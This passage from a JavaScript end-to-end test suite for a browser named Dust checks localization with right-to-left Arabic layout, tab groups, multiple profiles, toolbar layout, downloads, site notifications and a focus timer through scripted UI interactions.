    await click('[data-scene="aurora"]'); await until("behind the homepage", async () => run(await ui(), `(b => b?.naturalWidth > 600 && getComputedStyle(document.querySelector(".pictured .open span")).color === "rgb(255, 255, 255)")(document.querySelector(".backdrop"))`)); same((await state()).look.scene, "aurora", "kept");
    await click('[data-scene="plain"]'); await seen("only dust", `!document.querySelector(".backdrop") && !!document.querySelector("#motes")`); await send("panel", { name: null });
  });
}
if (!withKeys && (!wantedPart || wantedPart === 12)) {
  part = 12;
  if (wantedPart !== 12) { await stop(); await launch(); }
  const speak = async (language, dir = language === "ar" ? "rtl" : "ltr") => { await send("choose", { choice: { language } }); await until("language " + language, async () => run(await ui(), `document.documentElement.lang === "${language ?? "en"}" && document.documentElement.dir === "${dir}" && !!state`)); await until("menus too", async () => run(await popup(), `document.documentElement.lang === "${language ?? "en"}" && typeof shows === "object"`)); };
  const seen = async (what, expression) => until(what, async () => run(await ui(), expression));
  const shut = async () => { await popupKey("Escape", 27); await popupGone(); };
  const cut = `[...document.querySelectorAll("button, button span, .item span, h1, h2, h3, b, label, small, legend")].filter(n => n.childElementCount === 0 && n.offsetWidth && n.scrollWidth > n.clientWidth + 1 && getComputedStyle(n).display !== "inline" && !n.closest(".tab") && getComputedStyle(n).overflowX !== "visible").map(n => n.textContent)`;
  const boxOf = async selector => run(await ui(), `(r => ({ left: r.left, right: innerWidth - r.right, x: r.left + r.width / 2, y: r.top + r.height / 2, width: r.width }))(document.querySelector(${JSON.stringify(selector)}).getBoundingClientRect())`);
  for (const [language, tab, settings] of [["es", "Nueva pestaña", "Ajustes"], ["ar", "تبويب جديد", "الإعدادات"]]) await test(`Dust speaks ${language}, in its pages and menus`, async () => {
    await go(base, "Home"); await speak(language); same((await state()).tabs.length, 1, "the page stays open"); same((await state()).settings.language, language, "setting");
    same(await run(await ui(), `document.querySelector("#new-tab").title`), `${tab} (Ctrl+T)`, "a button"); await send("menu", { x: 700, y: 60 }); const text = await popupOpen(settings);
    for (const old of ["New tab", "Settings", "History", "Print", "Help", "Bookmarks"]) if (text.includes(old)) throw new Error(old + " is still English"); same(await inMenu(cut), [], "cut off in the menu"); await shut();
    await send("profile_menu", { x: 700, y: 60 }); await popupOpen(language === "es" ? "Yo" : "أنا"); same(await inMenu(cut), [], "cut off in the profile menu"); await shut();
    await send("shortcut", { name: "settings" }); await seen("settings", `state.view === "settings"`);
    for (const section of ["look", "home", "search", "tabs", "focus", "downloads", "keys", "shield", "privacy", "sites", "passwords", "clear", "about"]) { await run(await ui(), `openSection("${section}")`); await sleep(120); same(await run(await ui(), cut), [], "cut off in " + section); same(await run(await ui(), `document.documentElement.scrollWidth <= innerWidth`), true, section + " is not too wide"); }
    await send("panel", { name: "customize" }); await sleep(400); same(await run(await ui(), cut), [], "cut off in the panel"); await send("panel", { name: null });
  });
  await test("in Arabic the window runs from right to left, and the page makes room at the left", async () => {
    await go(base, "Home"); const back = await boxOf("#back"), menu = await boxOf("#menu"), first = await boxOf(".tab"); same([back.right < 60, menu.left < 60, first.right < 60], [true, true, true], "mirrored");
    const wide = async () => run(await site("127.0.0.1"), "innerWidth"), before = await wide(); await send("panel", { name: "history" }); await until("page is smaller", async () => await wide() < before); const panel = await boxOf("#panel"); same(panel.left < 1, true, "panel at the left"); same(Math.abs(before - await wide() - panel.width) < 2, true, "the page starts where the panel ends");
    await seen("history", `[...document.querySelectorAll("#panel small")].some(n => n.textContent.includes("\u2066127.0.0.1"))`); await send("panel", { name: null }); await until("whole again", async () => await wide() === before);
  });
  await test("in Arabic a tab is dragged to the left to come later", async () => {
    await send("new_tab"); await send("new_tab"); await until("three", async () => (await state()).tabs.length === 3); await sleep(500);
    const ids = (await state()).tabs.map(t => t.id), at = async id => run(await ui(), `(r => [r.left + r.width / 2, r.top + r.height / 2])(tabNodes.get(${id}).node.getBoundingClientRect())`), a = await at(ids[0]), b = await at(ids[1]), step = b[0] - a[0]; same(step < 0, true, "the second is at the left");
    const view = await ui(), mouse = (type, x, buttons) => cdp(view, "Input.dispatchMouseEvent", { type, x, y: a[1], button: "left", buttons, clickCount: 1 });
    await mouse("mousePressed", a[0], 1); for (const part of [0.1, 0.4, 0.8, 1.1]) { await mouse("mouseMoved", a[0] + step * part, 1); await sleep(40); } await sleep(350);
    same(Math.abs((await at(ids[0]))[0] - a[0] - step * 1.1) < 2, true, "follows the mouse"); same((await at(ids[1]))[0] > b[0], true, "neighbor made room"); await mouse("mouseReleased", a[0] + step * 1.1, 0);
    await until("new order", async () => (await state()).tabs.map(t => t.id).join() === [ids[1], ids[0], ids[2]].join());
  });
  await test("the language stays after a restart, and Windows decides again when asked to", async () => {
    await stop(); await launch(); same(await run(await ui(), `document.documentElement.dir`), "rtl", "still Arabic"); await send("menu", { x: 700, y: 60 }); await popupOpen("الإعدادات"); await shut();
    await send("shortcut", { name: "settings" }); await seen("chooser", `!!document.querySelector("select")`); await speak(null); same((await state()).profile.name, "Me", "the name of the first profile");
  });
}
if (!withKeys && (!wantedPart || wantedPart === 13)) {
  part = 13;
  if (wantedPart !== 13) { await stop(); await launch(); }
  const seen = async (what, expression) => until(what, async () => run(await ui(), expression));
  const kept = async name => (await state()).saved.find(g => g.name === name);
  const row = async () => { const s = await state(), away = s.groups.filter(g => g.away).map(g => g.id); return s.tabs.filter(t => !away.includes(t.group)).map(t => t.title[0] + (t.group ? "*" : "")).join(""); };
  const named = async title => (await state()).tabs.find(t => t.title === title).id;
  const openAll = async () => { await go(base, "Home"); for (const [p, t] of [["/second", "Second"], ["/link", "Link"]]) { await send("go", { text: base + p, new_tab: true }); await until(t, async () => { const s = await state(); return s.tabs.find(x => x.id === s.active).title === t && !s.loading; }); } };
  const press = async name => run(await ui(), `[...document.querySelectorAll("#kept button")].find(b => b.textContent === ${JSON.stringify(name)}).click()`);
  await test("a group is kept by itself, and one click puts it away or brings it back with its pages alive", async () => {
    await openAll();
    await send("tab_menu", { id: await named("Second"), x: 50, y: 30 }); await popupOpen("Add to new group"); await pick("Add to new group"); await popupOpen("Ungroup");
    await run(await popup(), `(i => { i.value = "Work"; i.dispatchEvent(new Event("input", { bubbles: true })); })(document.querySelector("input")); document.querySelector('[data-color="green"]').click()`);
    await until("in the bar", async () => (await kept("Work"))?.color === "green"); await popupKey("Escape", 27); await popupGone();
    await send("tab_menu", { id: await named("Link"), x: 50, y: 30 }); await popupOpen("Add to Work"); await pick("Add to Work"); await popupGone();
    await until("two pages", async () => (await kept("Work")).count === 2); await seen("shown", `!$("bookmarks").hidden && !$("all-groups").hidden`); await shot("group-open");
    await run(await site("/second"), "window.mark = 7");
    same([await row(), (await kept("Work")).showing], ["HS*L*", true], "at first");
    await press("Work"); await until("away", async () => await row() === "H"); same([(await kept("Work")).open, (await kept("Work")).count, (await state()).address], [false, 2, base + "/"], "put away");
    await shot("group-away");
    await press("Work"); await until("back", async () => await row() === "HS*L*"); same(await run(await site("/second"), "window.mark"), 7, "the page lived on");
  });
  await test("closing the last tab in the row does not bring a group back, and keys pass over it", async () => {
    await press("Work"); await until("away", async () => await row() === "H");
    await send("shortcut", { name: "next_tab" }); await sleep(200); same(await row(), "H", "next tab");
    await send("shortcut", { name: "new_tab" }); await until("new one", async () => await row() === "HN"); await send("shortcut", { name: "close_tab" }); await until("closed", async () => await row() === "H");
    await send("tab_action", { id: await named("Home"), action: "close_others" }); await sleep(200); same((await kept("Work")).count, 2, "pages");
  });
  await test("a closed group stays in the bar, also after a restart, and opens again", async () => {
    await press("Work"); await until("back", async () => await row() === "HS*L*");
    await send("group_menu", { group: (await state()).groups[0].id, x: 50, y: 30 }); await popupOpen("Close group"); await pick("Close group"); await popupGone();
    await until("closed", async () => (await state()).tabs.length === 1); same([(await kept("Work")).count, (await state()).groups.length], [2, 0], "kept");
    await stop(); await launch(); same((await kept("Work")).count, 2, "after a restart");
    await press("Work"); await until("open", async () => await row() === "HS*L*" || (await state()).tabs.length === 3); same((await state()).groups.length, 1, "one group");
    await press("Work"); await until("away again", async () => (await kept("Work")).open === false);
  });
  await test("resting on a group shows its pages, and one of them opens alone", async () => {
    const g = await kept("Work"); await send("kept_peek", { group: g.id, x: 60, y: 120 }); const text = await popupOpen("Second"); if (!text.includes("Link")) throw new Error(text); await shotPopup("peek");
    const press = async part => run(await popup(), `[...document.querySelectorAll(".row")].find(b => b.textContent.includes(${JSON.stringify(part)})).dispatchEvent(new PointerEvent("pointerdown", { button: 0, bubbles: true }))`);
    await press("Link"); await popupGone(); await until("alone", async () => await row() === "HL"); same([(await kept("Work")).open, (await kept("Work")).count], [false, 2], "the group itself");
    await send("shortcut", { name: "close_tab" }); await until("closed", async () => await row() === "H");
    await send("kept_peek", { group: g.id, x: 60, y: 120 }); await popupOpen("Second"); await send("kept_peek_end"); await popupGone();
  });
  await test("the list of all groups searches their pages too", async () => {
    await send("kept_list", { x: 60, y: 120 }); await popupOpen("Work"); await shotPopup("groups");
    await run(await popup(), `(b => { b.value = "secon"; b.dispatchEvent(new Event("input", { bubbles: true })); })(document.querySelector("input"))`); await popupOpen("Second");
    await run(await popup(), `(b => { b.value = "zzz"; b.dispatchEvent(new Event("input", { bubbles: true })); })(document.querySelector("input"))`); await popupOpen("No group matches"); await popupKey("Escape", 27); await popupGone();
  });
  await test("a tab dropped on a group in the bar goes into it", async () => {
    await send("go", { text: base + "/box", new_tab: true }); await until("Box", async () => await row() === "HB"); await sleep(400);
    const [from, to] = await run(await ui(), `[tabNodes.get(${await named("Box")}).node, document.querySelector("#kept button")].map(n => { const r = n.getBoundingClientRect(); return [r.left + r.width / 2, r.top + r.height / 2]; })`), view = await ui();
    const mouse = (type, [x, y], buttons) => cdp(view, "Input.dispatchMouseEvent", { type, x, y, button: "left", buttons, clickCount: 1 });
    await mouse("mousePressed", from, 1); for (const part of [0.1, 0.4, 0.7, 1]) { await mouse("mouseMoved", from.map((v, i) => v + (to[i] - v) * part), 1); await sleep(40); }
    await seen("aimed", `!!document.querySelector("#kept .aimed")`); await shot("drop"); await mouse("mouseReleased", to, 0);
    await until("in it", async () => (await kept("Work")).count === 3 && await row() === "H"); same((await uis()).length, 1, "windows");
  });
  await test("a group is renamed, moved and deleted from the bar, and private windows show none", async () => {
    const g = await kept("Work"); await send("kept_menu", { group: g.id, x: 60, y: 120 }); await popupOpen("Delete group");
    await run(await popup(), `(i => { i.value = "Study"; i.dispatchEvent(new Event("input", { bubbles: true })); })(document.querySelector("input"))`); await until("renamed", () => kept("Study"));
    await pick("Delete group"); await popupOpen("close its tabs"); await sleep(500); await pick("Delete group"); await until("gone", async () => !(await state()).saved.length); same((await state()).tabs.length, 1, "tabs");
    await seen("no button", `$("all-groups").hidden`);
  });
}
if (!withKeys && (!wantedPart || wantedPart === 14)) {
  part = 14;
  if (wantedPart !== 14) { await stop(); await launch(); }
  // Every profile is a Dust of its own. One that this one starts has its debugging port 50 further.
  const seen = async (what, expression) => until(what, async () => run(await ui(), expression));
  const hidden = target => run(target, "document.hidden");
  const size = async (width, height) => { await cdp(await ui(), "Emulation.setDeviceMetricsOverride", { width, height, deviceScaleFactor: 1, mobile: false }); await until(`width ${width}`, async () => await run(await ui(), "innerWidth") === width); await sleep(250); };
  const visible = `[...document.querySelectorAll("#toolbar button, #address-form")].filter(b => b.offsetWidth)`;
  const fits = async what => same(await run(await ui(), `${visible}.filter(b => { const r = b.getBoundingClientRect(); return r.left < -1 || r.right > innerWidth + 1; }).map(b => b.id || b.dataset.button)`), [], what);
  await test("the toolbar fits every width, and what has no room is behind one button", async () => {
    await go(base, "Home"); let before = 0;
    await send("set_look", { look: { ...(await state()).look, buttons: ["extensions", "private", "history", "copy_link", "devtools", "media", "downloads", "profile"] } }); await seen("all of them", `$("buttons").children.length >= 8`);
    for (const width of [530, 700, 1000, 1300, 1900, 2600]) {
      await size(width, 700); await fits(`outside at ${width}`); await shot(`bar-${width}`);
      const [address, more, out] = await run(await ui(), `[$("address-form").offsetWidth, !$("more").hidden, [...$("buttons").children].filter(b => b.hidden && isNeeded(b.dataset.button)).length]`);
      if (address < 200 || address > 1045 || more !== out > 0) throw new Error(`at ${width}: address ${address}, more ${more}, hidden ${out}`);
      if (address < before - 60) throw new Error(`the address shrank to ${address} at ${width}`); before = address;
      const overlap = await run(await ui(), `(() => { const r = ${visible}.map(b => b.getBoundingClientRect()).filter((_, i, all) => true), form = $("address-form").getBoundingClientRect(); return [...$("back").parentNode.children, ...$("buttons").children, $("more"), $("menu")].filter(b => b.offsetWidth).some(b => { const r = b.getBoundingClientRect(); return r.right > form.left + 1 && r.left < form.right - 1; }); })()`);
      same(overlap, false, `something covers the address at ${width}`);
    }
    await size(530, 700); await click("#more"); await popupOpen("Copy this page's link"); await pick("Copy this page's link"); await until("copied", async () => (await state()).notice === "Link copied."); await cdp(await ui(), "Emulation.clearDeviceMetricsOverride");
  });
  await test("many tabs become icons, and the open one keeps its name", async () => {
    for (let i = 0; i < 24; i++) await send("shortcut", { name: "new_tab" });
    await until("tabs", async () => (await state()).tabs.length === 25); await sleep(500); await shot("many-tabs");
    const [least, own] = await run(await ui(), `[Math.min(...state.tabs.map(t => tabNodes.get(t.id).node.offsetWidth)), tabNodes.get(state.active).node.offsetWidth]`);
    if (least > 60 || own < 110) throw new Error(`widths ${least} and ${own}`);
    await send("tab_action", { id: (await state()).tabs[0].id, action: "close_others" }); await until("one", async () => (await state()).tabs.length === 1);
  });
  await test("another profile takes the place of the window, and comes back with its page alive", async () => {
    await go(base + "/second", "Second"); await run(await site("/second"), "window.mark = 5"); same(await run(await ui(), `$("people").hidden`), true, "with one profile");
    await send("profile_add", { name: "Dev", color: "green", open: false }); await seen("a row of them", `$("people").children.length === 2 && !$("people").hidden`);
    const p = (await state()).profiles.find(p => p.name === "Dev"), me = await ui(), own = debugPort;
    await shot("people"); await run(me, `document.querySelector('#people [data-person="${p.id}"]').click()`);
    const other = own + 50; debugPort = other;
    await until("the other one", async () => (await uis()).length === 1 && await run(await ui(), "!!state && state.profile.name === 'Dev'"), 20000); await sleep(400); await shot("dev");
    const theirs = await run(await ui(), "[screenX, innerWidth]"); same(await hidden(await ui()), false, "the other shows");
    debugPort = own; await until("this one stepped aside", async () => hidden(await ui())); same(await run(await ui(), "[screenX, innerWidth]"), theirs, "place and width");
    debugPort = other; await run(await ui(), `document.querySelector('#people [data-person="first"]').click()`);
    debugPort = own; await until("back", async () => !await hidden(await ui())); same(await run(await site("/second"), "window.mark"), 5, "page"); same((await state()).tabs.length, 1, "tabs");
    debugPort = other; await until("the other stepped aside", async () => hidden(await ui())); debugPort = own;
  });
  await test("a profile pulled out of the row gets its own window, and goes back behind the other", async () => {
    const own = debugPort, other = own + 50, dev = (await state()).profiles.find(p => p.name === "Dev").id;
    await send("profile_tear", { id: dev, x: 400, y: 300 }); debugPort = other; await until("beside", async () => !await hidden(await ui())); debugPort = own; await sleep(500); same(await hidden(await ui()), false, "this one stays"); same(await run(await site("/second"), "window.mark"), 5, "page");
    const mine = await run(await ui(), "screenX"); debugPort = other; same(await run(await ui(), "screenX") !== mine, true, "at another place");
    await send("profile_menu", { x: 600, y: 60 }); await popupOpen("Back into one window"); await pick("Back into one window"); await until("behind", async () => hidden(await ui())); debugPort = own; same(await hidden(await ui()), false, "the other shows");
    await send("profile_place", { id: dev, to: 0 }); await until("first in the row", async () => (await state()).profiles[0].id === dev && run(await ui(), `$("people").children[0].dataset.person === "${dev}"`)); await send("profile_place", { id: dev, to: 1 });
    const spots = await run(await ui(), `[...$("people").children].map(n => { const r = n.getBoundingClientRect(); return [r.x + r.width / 2, r.y + r.height / 2]; })`), t = await ui(); await sleep(300);
    const mouse = (type, [x, y]) => cdp(t, "Input.dispatchMouseEvent", { type, x, y, button: "left", buttons: type === "mouseReleased" ? 0 : 1, clickCount: 1 });
    await mouse("mousePressed", spots[1]); for (let i = 1; i <= 6; i++) await mouse("mouseMoved", [spots[1][0] + (spots[0][0] - 12 - spots[1][0]) * i / 6, spots[1][1]]); await mouse("mouseReleased", [spots[0][0] - 12, spots[0][1]]); await until("carried to the front", async () => (await state()).profiles[0].id === dev); await sleep(300);
    const first = [spots[0][0], spots[0][1]]; await mouse("mousePressed", first); for (let i = 1; i <= 6; i++) await mouse("mouseMoved", [first[0] + 30 * i, first[1] + 40 * i]); await shot("person-out"); await mouse("mouseReleased", [first[0] + 180, first[1] + 240]); debugPort = other; await until("out again", async () => !await hidden(await ui()));
    const theirs = child.pid; await send("shortcut", { name: "settings" }); await send("close_view"); await send("profile_menu", { x: 600, y: 60 }); await popupOpen("Back into one window"); await pick("Back into one window"); await until("behind", async () => hidden(await ui())); debugPort = own; await send("profile_place", { id: dev, to: 1 }); await until("last", async () => (await state()).profiles[1].id === dev);
  });
  await test("only what is ticked is copied from another profile", async () => {
    const own = debugPort, dev = (await state()).profiles.find(p => p.name === "Dev").id, folder = path.join(dir, "Profiles", dev), write = (f, change) => { const at = path.join(folder, f), now = fs.existsSync(at) ? JSON.parse(fs.readFileSync(at, "utf8")) : {}; fs.writeFileSync(at, JSON.stringify(Object.assign(now, change))); };
    write("look.json", { style: { color: "#d46a2a", light: {}, dark: {}, corners: 3, font: "book" }, density: "roomy" }); write("settings.json", { zoom: 125 }); const before = await state();
    await send("show_view", { name: "profiles" }); await seen("card", `!!$("copy-card")`); await run(await ui(), `document.querySelector('#copy-card [value="themes"]').click(); $("copy-go").click()`);
    await until("copied", async () => (await state()).look.style.color === "#d46a2a"); await shot("copy-card"); const s = await state(); same([s.look.density, s.settings.zoom], [before.look.density, before.settings.zoom], "the rest stays");
    await send("profile_copy", { from: dev, parts: ["appearance", "preferences"] }); await until("more", async () => { const s = await state(); return s.look.density === "roomy" && s.settings.zoom === 125; }); await send("profile_copy", { from: "first", parts: ["settings"] });
    await send("set_look", { look: before.look }); await send("choose", { choice: { zoom: 100 } }); await send("close_view"); debugPort = own;
  });
  await test("a tab goes to another profile, and closes here only when it is there", async () => {
    const own = debugPort, other = own + 50;
    await send("go", { text: base + "/link", new_tab: true }); await until("two", async () => (await state()).tabs.some(t => t.title === "Link"));
    await send("tab_menu", { id: (await state()).active, x: 90, y: 30 }); await popupOpen("Move to Dev"); await inMenu(`[...document.querySelectorAll(".item")].find(b => b.textContent.includes("Move to Dev")).click()`);
    await until("gone here", async () => (await state()).tabs.length === 1); debugPort = other;
    await until("there", async () => (await state()).tabs.some(t => t.title === "Link")); same(await hidden(await ui()), false, "shows"); debugPort = own; same(await hidden(await ui()), true, "aside");
  });
  await test("closing the window that shows closes the ones behind it, and their tabs come back", async () => {
    const own = debugPort, mine = child; debugPort = own + 50;
    mine.stopping = true; await send("shortcut", { name: "close_window" }); await until("all closed", () => mine.exitCode !== null, 15000); debugPort = own; sockets.clear(); await released();
    await launch(); same((await state()).profile.name, "Me", "starts as before"); await until("its tab", async () => (await state()).tabs.some(t => t.title === "Second" || (t.url ?? "").includes("second")));
  });
}
if (!withKeys && (!wantedPart || wantedPart === 15)) {
  part = 15;
  if (wantedPart !== 15) { await stop(); await launch(); }
  const seen = async (what, expression) => until(what, async () => run(await ui(), expression));
  const there = async name => run(await ui(), `(b => !!b && b.offsetWidth > 0)(document.querySelector('#buttons [data-button="${name}"]'))`);
  const file = async () => (await state()).downloads.find(d => d.name.startsWith("slow-")), act = async label => run(await popup(), `document.querySelector('.download [aria-label="${label}"]').click()`);
  await test("nothing is seen before the colours are there, and the icons are Dust's own", async () => {
    await go(base, "Home"); same(await run(await ui(), `document.documentElement.className.includes("painted")`), true, "painted");
    same(await run(await ui(), `(r => { r.classList.remove("painted"); const v = getComputedStyle($("toolbar")).visibility; r.classList.add("painted"); return v; })(document.documentElement)`), "hidden", "before that");
    for (const page of [ui, popup]) same(await run(await page(), `document.fonts.load('16px "Dust Icons"', "\\uE896").then(f => f.length)`), 1, "the font");
  });
  await test("buttons that only mean something at times are only there then", async () => {
    for (const name of ["downloads", "media", "extensions"]) same(await there(name), false, name);
    await send("panel", { name: "media" }); await until("media", () => there("media")); await send("panel", { name: "media" }); await until("gone", async () => !await there("media"));
  });
  await test("a download shows below its button by itself, and can be stopped there", async () => {
    await go(base, "Home"); await send("go", { text: base + "/slow-file" }); await popupOpen("slow-"); await until("its button", () => there("downloads")); await sleep(500); await shotPopup("files"); await shot("files-bar");
    same(await run(await popup(), `document.querySelectorAll(".download").length`), 1, "rows"); await act("Pause"); await until("paused", async () => (await file()).paused); await until("said there", async () => (await popupText()).includes("Paused"));
    await act("Continue"); await until("goes on", async () => !(await file()).paused); await act("Cancel"); await until("canceled", async () => (await file()).status === "Canceled"); await until("said there too", async () => (await popupText()).includes("Canceled"));
    await until("goes by itself", async () => !(await popupText()), 9000);
  });
  await test("the whole address is shown, or only the site when that is chosen", async () => {
    const long = `${base}/second#${"part-of-a-long-address/".repeat(12)}`; await go(long, "Second"); await until("there", async () => (await state()).address === long); const shown = async () => run(await ui(), `[$("address").value, $("address").scrollLeft]`);
    same(await shown(), [long, 0], "all of it, from its start"); await shot("address-full");
    await send("shortcut", { name: "settings" }); await seen("its switch", `!!document.querySelector('[aria-label="Full address"]')`);
    await run(await ui(), `document.querySelector('[aria-label="Full address"]').click()`); await until("off", async () => !(await state()).look.full_address); await send("close_view");
    await until("only the site", async () => (await shown())[0] === base.slice(7)); await shot("address-site");
    await run(await ui(), `$("address").onfocus()`); await until("whole to change it", async () => (await shown())[0] === long); await run(await ui(), `$("address").onblur()`);
    await send("set_look", { look: { ...(await state()).look, full_address: true } }); await until("whole again", async () => (await shown())[0] === long);
  });
  await test("one that is done says so, and its button opens the list again", async () => {
    await send("go", { text: `${base}/file/list-browser-test-${stamp}.pdf` }); await popupOpen("list-browser"); await until("done", async () => (await popupText()).includes("Done")); await until("goes by itself", async () => !(await popupText()), 9000);
    await click('[data-button="downloads"]'); await popupOpen("list-browser"); await sleep(5500); await popupOpen("list-browser"); await shotPopup("files-done");
    await run(await popup(), `document.querySelector('[aria-label="Show all downloads"]').click()`); await until("its page", async () => (await state()).view === "downloads"); await popupGone(); await shot("files-page");
    for (const name of fs.readdirSync(downloads).filter(n => n.includes(`browser-test-${stamp}`) || n.startsWith(`slow-${stamp}`))) fs.rmSync(path.join(downloads, name), { force: true });
  });
}
if (!withKeys && (!wantedPart || wantedPart === 16)) {
  part = 16;
  if (wantedPart !== 16) { await stop(); await launch(); }
  const cards = async () => (await targets()).find(t => t.url === "https://browser-ui.invalid/notices"), seen = async (what, expression) => until(what, async () => run(await ui(), expression));
  const read = async () => { const t = await cards(); return t ? run(t, `[...document.querySelectorAll(".notice:not(.leaves)")].map(n => [n.querySelector(".host").textContent, n.querySelector("b").textContent, n.querySelector("p")?.textContent ?? ""])`) : []; };
  const press = async (selector, n = 0) => run(await cards(), `document.querySelectorAll(${JSON.stringify(selector)})[${n}].click()`);
  const ring = async (title, options = {}) => run(await site(base + "/"), `(() => { const n = new Notification(${JSON.stringify(title)}, ${JSON.stringify(options)}); window.told ??= []; for (const e of ["show", "click", "close"]) n.addEventListener(e, () => told.push(e + ":" + n.title)); return n.title; })()`);
  const told = async () => run(await site(base + "/"), "window.told ?? []"), host = base.slice(7), gone = async () => until("no cards", async () => { const t = await cards(); return !t || !(await run(t, `document.querySelectorAll(".notice").length`)); });
  await test("a site that was allowed shows its notification as a card of Dust's", async () => {
    await go(base, "Home"); const answer = run(await site(base + "/"), "Notification.requestPermission()", { userGesture: true });
    await until("question", async () => (await state()).prompt?.text.includes("show notifications")); await send("answer", { id: (await state()).prompt.id, allow: true, always: true }); same(await answer, "granted", "answer");
    await ring("Ahmed sent a message", { body: "The lesson starts at eight. <b>Bring</b> the book." }); await until("card", async () => (await read()).length === 1, 20000);
    same(await read(), [[host, "Ahmed sent a message", "The lesson starts at eight. <b>Bring</b> the book."]], "what it says, as text"); await until("the page knows", async () => (await told()).includes("show:Ahmed sent a message")); await sleep(500); await shot("notice", await cards());
  });
  await test("the page still knows that it may after a visit, and a click opens its tab", async () => {
    await gone().catch(() => press(".does [aria-label=Close]")); await go(base + "/second", "Second"); await go(base, "Home"); await until("known at once", async () => await run(await site(base + "/"), "Notification.permission") === "granted");
    const first = (await state()).active; await send("new_tab"); await until("another tab", async () => (await state()).active !== first);
    await ring("Come back"); await until("card", async () => (await read()).some(c => c[1] === "Come back")); await press(".notice"); await until("its tab", async () => (await state()).active === first); await gone();
    await until("the page heard", async () => (await told()).includes("click:Come back"));
  });
  await test("what a service worker is asked to show looks the same, and one with the same tag takes its place", async () => {
    await run(await site(base + "/"), `navigator.serviceWorker.register("/worker.js").then(() => navigator.serviceWorker.ready).then(r => r.showNotification("From the worker", { body: "one", tag: "chat", requireInteraction: true, actions: [{ action: "a", title: "b" }] }))`); await until("card", async () => (await read()).some(c => c[1] === "From the worker"));
    await ring("Newer", { tag: "chat", requireInteraction: true }); await until("one card", async () => { const c = await read(); return c.length === 1 && c[0][1] === "Newer"; }); await sleep(7600); same((await read()).length, 1, "stays, as it asked"); await press(".does [aria-label=Close]"); await gone();
  });
  await test("many are a short list, and go by themselves or all at once", async () => {
    for (let i = 1; i <= 5; i++) await ring(`Number ${i}`); await until("three", async () => { const c = await read(); return c.length === 3 && c[2][1] === "Number 5"; }); same((await read()).map(c => c[1]), ["Number 3", "Number 4", "Number 5"], "the newest"); same(await run(await cards(), `document.querySelector(".many span").textContent`), "2 more", "the rest"); await sleep(500); await shot("notices", await cards());
    await press(".many button"); await gone(); await ring("Short"); await until("card", async () => (await read()).length === 1); await until("goes by itself", async () => !(await read()).length, 10000);
  });
  await test("the settings list the site, show how one looks, and hide what they say", async () => {
    await send("shortcut", { name: "settings" }); await seen("settings", `!!document.querySelector('[data-section="notices"]')`); await run(await ui(), `document.querySelector('[data-section="notices"]').click()`); await seen("the site", `document.querySelector(".notice-site")?.textContent.includes(${JSON.stringify(host)})`); await shot("notice-settings");
    await run(await ui(), `[...document.querySelectorAll("button")].find(b => b.textContent === "Show one").click()`); await until("shown", async () => (await read()).some(c => c[0] === "Dust")); await press(".does [aria-label=Close]"); await gone();
    await run(await ui(), `document.querySelector('[aria-label="Show what they say"]').click()`); await until("kept", async () => !(await state()).settings.notice_text); await ring("Secret", { body: "words" }); await until("only from whom", async () => JSON.stringify(await read()) === JSON.stringify([[host, "New notification", ""]]));
    await press(".does [aria-label=Close]"); await gone(); await send("choose", { choice: { notice_text: true } });
  });
  await test("the bell on a card turns the site off, and settings turn it on again", async () => {
    await ring("One too many"); await until("card", async () => (await read()).length === 1); await press(".does button"); await gone(); await until("denied", async () => await run(await site(base + "/"), "Notification.permission") === "denied");
    await run(await site(base + "/"), `new Notification("Ignored"); 0`); await sleep(500); same(await read(), [], "nothing"); await seen("blocked in the list", `document.querySelector(".notice-site")?.textContent.includes("Blocked")`);
    await run(await ui(), `document.querySelector(".notice-site input").click()`); await until("granted", async () => await run(await site(base + "/"), "Notification.permission") === "granted"); await ring("Back again"); await until("card", async () => (await read()).length === 1); await press(".does [aria-label=Close]"); await gone();
  });
}
if (!withKeys && (!wantedPart || wantedPart === 19)) {
  part = 19;
  process.env.BROWSER_TEST_MINUTE_MS = "1000"; process.env.BROWSER_TEST_LOOKED = "1"; await stop(); await launch();
  const seen = async (what, expression) => until(what, async () => run(await ui(), expression)), host = "127.0.0.1", chip = async () => run(await ui(), `$("focus-text").textContent`);
  const begin = async (rounds, minutes) => { await send("shortcut", { name: "focus_mode" }); await popupOpen("Focus on this tab"); await run(await popup(), `(() => { const own = document.querySelector(".own"), many = document.querySelector(".focuscard select"); own.value = ${minutes}; own.dispatchEvent(new Event("input")); many.value = ${rounds}; many.dispatchEvent(new Event("change")); [...document.querySelectorAll(".flip")].filter((f, i) => f.ariaChecked !== String(i === 2)).forEach(f => f.click()); })()`); await shot("focus-start", await popup()); await run(await popup(), `[...document.querySelectorAll(".primary")].at(-1).click()`); await until("on", async () => (await state()).focus); };
  await test("a session of rounds rests between them, tells it, and counts only the work", async () => {
    await go(base + "/", "Home"); await begin(2, 3); await seen("quiet", `getComputedStyle($("buttons")).display === "none"`); same((await state()).focus.rounds, 2, "rounds");
    await until("a break", async () => (await state()).focus.resting, 8000); if (!(await chip()).startsWith("Break")) throw new Error(await chip());
    const card = await until("card", async () => (await targets()).find(t => t.url === "https://browser-ui.invalid/notices")); await until("says so", async () => (await run(card, "document.body.innerText")).includes("Time for a break"));
    await click("#focus-chip"); await popupOpen("End the break"); await shot("focus-break", await popup()); await run(await popup(), `[...document.querySelectorAll("button")].find(b => b.textContent.includes("End the break")).click()`); await until("second round", async () => { const f = (await state()).focus; return !f.resting && f.round === 2; }); await popupKey("Escape", 27); await popupGone();
    await until("over", async () => (await state()).focus.over, 8000); await click("#over-leave"); await until("left", async () => !(await state()).focus);
    await send("show_view", { name: "time" }); await seen("statistics", `spent && spent.days[spent.today]?.rounds === 2`); const worked = await run(await ui(), "spent.days[spent.today].focus / 60000"); if (worked < 5 || worked > 7) throw new Error("minutes: " + worked);
    await run(await ui(), `openTime("focus")`); await seen("its page", `document.querySelectorAll("#time .facts b")[2]?.textContent === "2"`); await shot("time-focus"); await send("close_view");
  });
  await test("a paused session waits, also while Dust is closed", async () => {
    await go(base + "/second", "Second"); await begin(1, 60); await click("#pause-focus"); await until("paused", async () => (await state()).focus.paused); const left = (await state()).focus.left; await sleep(700); same((await state()).focus.left, left, "stands still"); if (!(await chip()).includes("paused")) throw new Error(await chip());
    await stop(); await launch(); const f = await until("still there", async () => (await state()).focus); same([f.paused, Math.abs(f.left - left) < 5, (await state()).notice.includes("waited")], [true, true, true], "after a restart");
    await click("#pause-focus"); await until("goes on", async () => { const f = (await state()).focus; return !f.paused && f.ends > Date.now(); }); await click("#leave-focus"); await until("left", async () => !(await state()).focus); await stop(); await launch(); await sleep(500); same((await state()).focus, null, "not again");
  });
